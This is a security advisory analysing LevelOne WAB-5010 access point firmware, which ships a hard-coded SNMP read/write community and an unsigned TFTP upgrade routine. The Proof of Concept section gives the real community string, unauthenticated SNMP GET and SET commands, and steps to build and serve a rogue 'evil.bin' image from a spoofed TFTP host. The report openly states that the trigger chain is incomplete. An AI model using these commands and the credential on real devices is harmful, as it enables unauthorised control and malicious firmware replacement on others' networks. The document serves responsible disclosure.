# LevelOne WAB-5010 — Hard-coded SNMP read/write community (a1sev5y7c39k) exposes vendor MIB read/write and unsigned TFTP firmware-upgrade routine (trigger chain partially confirmed)

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-798 (Use of Hard-coded Credentials); secondary CWE-306 (Missing Authentication for Critical Function), CWE-494 (Download of Code Without Integrity Check) |
| CVSS 3.1 | 5.4 `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N` (confirmed unauthenticated LAN SNMP MIB read/write via hard-coded community; 7.5 `CVSS:3.1/AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` conditional on resolving the second trigger OID and spoofing `AC_IP_ADDRESS`) |
| Affected firmware | `WAB-5010_MEYS.zip` — 4 SquashFS images (V2 / V2-S Build20200108, V3 / V3-S Build20200102); analysed image `WAB-5010-V2-Build20200108101353-EN.ubin` (`etc/lsb-version`: `LevelOne-WAB-5010-V2-Build20200108101353`, QSDK QCA9558.LN, Linux 3.3.8, MIPS32 BE, board `cus227`) |
| SHA-256 | ZIP `f2a8500bb05f75ace5a469c2b65d88e3ea2397d0a0e54c7d690296579026d28f`; analysed `.ubin` `9540a47e7ecf48a183b12f3c24cc665ab5d366704f73b3abe19b2ba50d836841` |
| Vendor | LevelOne |
| Firmware ID | B14-22 |
| Report date | 2026-12-28 |

## Summary
The SNMP agent of the LevelOne WAB-5010 access point is enabled at boot and configured with a single read/write community
string that is compiled into the firmware (`rwcommunity a1sev5y7c39k`); the same string is in `bin/systemconf` and `sbin/snmpd`.
Anyone on the LAN segment who sends this public string gets full read access to the vendor MIB and the right to write its
objects — no account, session or other credential is involved. Among the writable objects is the vendor "Upgrade sw" file
name, which feeds an agent routine that downloads the named file with TFTP and hands it to the firmware flash routine;
that routine never verifies a signature (the only check is an MD5 stored in the image itself plus a 2-byte magic).
In full-system QEMU the vendor-started agent answered the hard-coded community and ignored `public`/`private`, and a
single unauthenticated SET on the "Upgrade sw" object was accepted; the download → upgrade → image gate → flash write
steps were then executed in the same guest with the vendor's unmodified binaries and scripts (details and limits below).

## Vulnerability Details
All paths are inside the SquashFS of the `.ubin`; "offset" means file offset in the named binary (virtual address = offset + 0x400000).

1. **Where the community comes from** — `etc/rc.d/S65sysconfig` → `etc/init.d/sysconfig:15` runs `/bin/systemconf --init`.
   `bin/systemconf` (offsets 0x29568, 0x295a0, 0x2a944–0x2a9a0) writes `rwcommunity a1sev5y7c39k` / `rocommunity a1sev5y7c39k`
   into `/var/run/snmpd.conf`, copies `/sbin/snmpd` to `/var/snmpd`, starts it and guards it with `checkapp`. The agent itself
   regenerates the same file (offset 0xd7290 / 0xd72c8, code 0x42bc8c–0x42bdb8) whenever it receives an `++ACIP++…--ACIP--`
   datagram on UDP 7001. `etc/config/firewall` has `input ACCEPT` for the LAN zone and `agentAddress udp:161` binds all addresses.
   ![image](image/1.png)
2. **Writable "Upgrade sw" object** — the vendor MIB is registered in a UCD-style variable table (data 0xe50c0–0xe5300,
   handler 0x42c020, column jump table at 0x4d764c). Object `.1.3.6.1.4.1.33980.100.1.9.2.0` (OCTET STRING, writable) returns the
   write method 0x431e9c, which copies the SET value into the global buffer 0x5001fc (`memcpy`, code 0x431f8c–0x431fa8).
3. **What the agent does with it** — the upgrade thread (0x42b1cc, body 0x42b1e0–0x42b40c) calls `killallapp(1)`,
   `system("echo 1 >/proc/sys/vm/drop_caches")`, then `sprintf(cmd, "%s -r %s  %s", "tftp -g -l /var/downsw.bin", g_0x5001fc,
   inet_ntoa(g_0x500304))` and `do_system(cmd)`; `g_0x500304` is `AC_IP_ADDRESS` of `etc/config/systemconf/config/lan.conf`
   (default `192.168.188.1`). Afterwards it runs `do_system("(sleep 3; /var/upgrade-app downsw.bin )&")`.
   The thread is created by `pthread_create(…, 0x42b1cc, NULL)` at 0x42b6f8 ("Create upsw_thread"), reached from two write
   methods whose action branch tests the written value for 1: 0x434e7c (0x434f90–0x434fa8 → 0x42b654 → 0x42b11c) and 0x434ff0
   (0x435278–0x435290 → 0x42b688). I.e. a second SNMP write is the trigger. The agent itself does not verify the downloaded file.
   ![image](image/2.png)
4. **Executor and the only gate** — `/var/upgrade-app` is the copy of `usr/sbin/sysupgrade.sh` made by `usr/sbin/dev-init.sh:60`;
   line 29 runs `/sbin/sysupgrade <file>` (with `-n` when settings are reset). `sbin/sysupgrade:157-167` calls `platform_check_image`
   and, for board `cus227` (`lib/ar71xx.sh:223-224`), `lib/upgrade/platform.sh:254-267` compares (a) bytes 0..15 of the image
   (printed by `hexdump` as 32 hex digits) with the MD5 of everything behind byte 512 and (b) bytes 512..513 with the first two
   bytes of the flash `firmware` partition (`lib/ar71xx.sh:10-21`, read through `/dev/mtdblockN`). Both values are chosen by
   whoever builds the image; no key, certificate or version check exists anywhere in the rootfs.
5. **Flash write** — `platform_do_upgrade_cus227` (`lib/upgrade/cus227.sh:106-114`): `dd bs=512 skip=1 if=$file | mtd write - fw-2`,
   optional `mtd -e rootfs_data jffs2write …`, then `fw_setenv` swaps the U-Boot boot arguments to the second bank.
   ![image](image/3.png)

## Proof of Concept
Scripts are in `poc/` (stdlib-only SNMP client, image builder, VM harness).
1. Build an image in the vendor's update format — `poc/make_poc_image.py` writes `[16 raw MD5 bytes][496 zero bytes][payload]`;
   `poc/build_poc_images.sh <vendor .ubin> <dir>` produces `evil.bin` (vendor rootfs rebuilt with one added boot script
   `/pwned.sh` ← `/etc/rc.d/S99zz-pwned`, trailing bytes appended (note: on real flash, a rebuilt SquashFS must be padded/sized to preserve the fixed kernel uImage MTD partition offset); header MD5 `237cfd3e544db685af620cd3f4d47c71`
   equals `md5` of the payload, magic `6873`).
2. Serve the file with TFTP as `AC_IP_ADDRESS` (default 192.168.188.1) — on the default static LAN (192.168.188.253/24) this is
   any host that owns or spoofs that address.
3. `python3 poc/poc_snmp_upgrade.py -H <device> -p 161 -v 2c -c a1sev5y7c39k get 1.3.6.1.2.1.1.1.0` — answers without any credential.
4. `python3 poc/poc_snmp_upgrade.py -H <device> -c a1sev5y7c39k set 1.3.6.1.4.1.33980.100.1.9.2.0=s:evil.bin` — accepted (`noError`, verified).
5. Write the trigger object with the value 1 (write methods 0x434e7c / 0x434ff0) — **its OID was not identified** (see Emulation Verification);
   the agent then downloads the file and runs the flash routine, which accepts the image built in step 1.

## Emulation Verification
Level 1, full-system QEMU (`qemu-system-mips -M malta -cpu 24Kf -m 256`, big-endian MIPS32) with the unmodified vendor
SquashFS tree as initramfs; vendor `/etc/preinit`, `/sbin/init`, `rcS` and all daemons run as shipped (`poc/emu/run_vm.sh`,
`vmd.py`, logs in `poc/emu/logs/`).
- `poc/emu/final_run.sh`: inside the guest `/var/run/snmpd.conf` contains `rwcommunity a1sev5y7c39k`; `/var/snmpd -p … -c /var/run/snmpd.conf`
  (started by `systemconf`) listens on `0.0.0.0:161`. From the network namespace: `public` and `private` → no answer (2 tries × 2 s);
  `a1sev5y7c39k` → `sysDescr "Linux WAB-5010 4.19.0-21-4kc-malta…"`, `sysObjectID 1.3.6.1.4.1.33980.100.1.1.1.1.10`, `sysName "WAB-5010"`
  (SNMPv2c and v1), vendor scalars: product `WAB-5010`, version `LevelOne-WAB-5010-V2-Build20200108101353`, web user name `admin`
  (`.100.1.1.1.1.62.1`). (A GETNEXT walk of the vendor tree, 881 OIDs, was done earlier on a lab-config copy of the same binary.)
- **Unauthenticated write**: `set 1.3.6.1.4.1.33980.100.1.9.2.0=s:evil.bin` → `error-status=0 (noError)`, value echoed.
  ![image](image/4_emulation.png)
- **Not achieved: the trigger write.** The thread-starting write methods (0x434e7c, 0x434ff0) are wired through a second, larger variable
  table; its OID could not be resolved in the time available. Setting the INTEGER objects `.100.1.1.1.1.{5,6,7,8,27,33,34,40,43,46,47,49,50,51,52,53,54,58,59,60}.1`
  to 1 was accepted (others answered `undoFailed`) but started no download. One of the probe writes made the guest run the vendor
  upgrade scripts and reboot (`poc/emu/logs/console_final_boot.log`, lines 183–201) — not attributed to a specific object.
- **Download → flash routine with vendor code** (command line typed by the lab operator because of the previous point):
  `tftp -g -l /var/downsw.bin -r mini2.bin 192.168.188.1` → `rc=0`, 183299 bytes, `md5sum` identical to the host copy; then
  `/var/upgrade-app downsw.bin` → console: `Invalid image, hardware ID mismatch, hw: image:6873.` — the MD5 gate **passed** and only the
  comparison with the flash partition fails, because QEMU has no `/proc/mtd`. Running the vendor `platform_check_image` directly:
  unmodified environment `rc=1`; with a stand-in for the flash read (a shipped firmware partition starts with `68 73`) `rc=0`;
  one flipped payload byte → `Invalid image. Contents do not match checksum` (`rc=1`). The vendor flash routine
  `platform_do_upgrade_cus227` on the downloaded file reaches `mtd write - fw-2` and stops only with `Could not open mtd device: fw-2`.
  ![image](image/5_emulation.png)
- Limits / adaptations (disclosed): the 17 MB `evil.bin` could not be transferred (QEMU's built-in TFTP server stalled at
  1,679,360 bytes), so the chain was run with a 183 KB stand-in that has the same header format; NAND flash and U-Boot do not exist in
  QEMU, so nothing was written or booted. Lab additions: `/dev/mtdblock5` as a regular file (so `S15maccheck` takes its normal
  branch), a `/rom/etc` copy, `/tmp/sysinfo/board_name=cus227` set after boot (the Malta kernel reports no CUS227 machine, otherwise
  `sysupgrade` says "not yet supported on unknown"), `/tmp/upgrade.log` symlinked to `/dev/console`, and the NIC without slirp
  `restrict=on` (it dropped the agent's UDP replies); the VM runs in a private network namespace whose only peer is 127.0.0.1.

**Verification notes.** Re-verified against the extracted squashfs (ZIP hash as in the queue entry): all line numbers of
`lib/upgrade/platform.sh`, `cus227.sh`, `usr/sbin/sysupgrade.sh`, `usr/sbin/upgradecw.sh`, `etc/init.d/sysconfig`, `lan.conf`,
`etc/config/firewall`; strings and disassembly of `sbin/snmpd` / `bin/systemconf` with PLT resolution (`poc/emu/snmpd_disasm.py`).
Corrections to the original analysis (`analysis_batch_14/runs/B14-22/report.md`): (1) its "offsets" for the community strings
(0x1613–0x1621, 0x1791–0x1794, 0x3583–0x3585) were `strings | grep -n` line numbers, not file offsets — real offsets are given above.
(2) The TFTP server is not chosen by the attacker: it is always `AC_IP_ADDRESS` (lan.conf); the attacker controls the file name only.
(3) `.1.3.6.1.4.1.33980.100.3.1.15–25` (the cited "Upgrade sw" OID table) is not registered for access — the agent answers `noSuchObject`;
   those entries are trap OIDs. The writable objects are `.100.1.9.N.0`; `.100.1.9.2.0` is the "Upgrade sw" file name.
(4) A second write (object value = 1) is required to start the download; its OID remains open. (5) The header carries the 16 raw
   digest bytes, not 32 hex characters. (6) The CAPWAP/WTP path was not re-verified (static strings only). (7) The pre-existing
   `emulation_evidence/` (boot record) was reused for the boot facts.

## Impact
An adjacent, unauthenticated attacker with the firmware's public community string can read the whole vendor MIB and change its
settings; if the unresolved second SNMP trigger OID and `AC_IP_ADDRESS` TFTP delivery are also satisfied on real hardware (with partition-aligned image sizing), the unsigned TFTP upgrade path could further allow firmware modification (unverified end-to-end in emulation). Resetting the device does not help: the string is compiled in.

## Suggested Remediation
1. Remove the hard-coded community; require a per-device random community (or SNMPv3 with authentication) and make SNMP write
   access opt-in and LAN-firewalled.
2. Sign firmware images (e.g. an Ed25519/RSA signature over the payload verified by a public key in the bootloader) and refuse
   unsigned or older images in `platform_check_image` and in U-Boot.
3. Download firmware over an authenticated channel from a configured, verified AC and verify it in the agent before calling `upgrade-app`.

## References
- Firmware URL: https://download.level1.info/Project/Firmware/WAB-5010_MEYS.zip
- Firmware ID: B14-22
- CWE-798: https://cwe.mitre.org/data/definitions/798.html · CWE-306: https://cwe.mitre.org/data/definitions/306.html · CWE-494: https://cwe.mitre.org/data/definitions/494.html
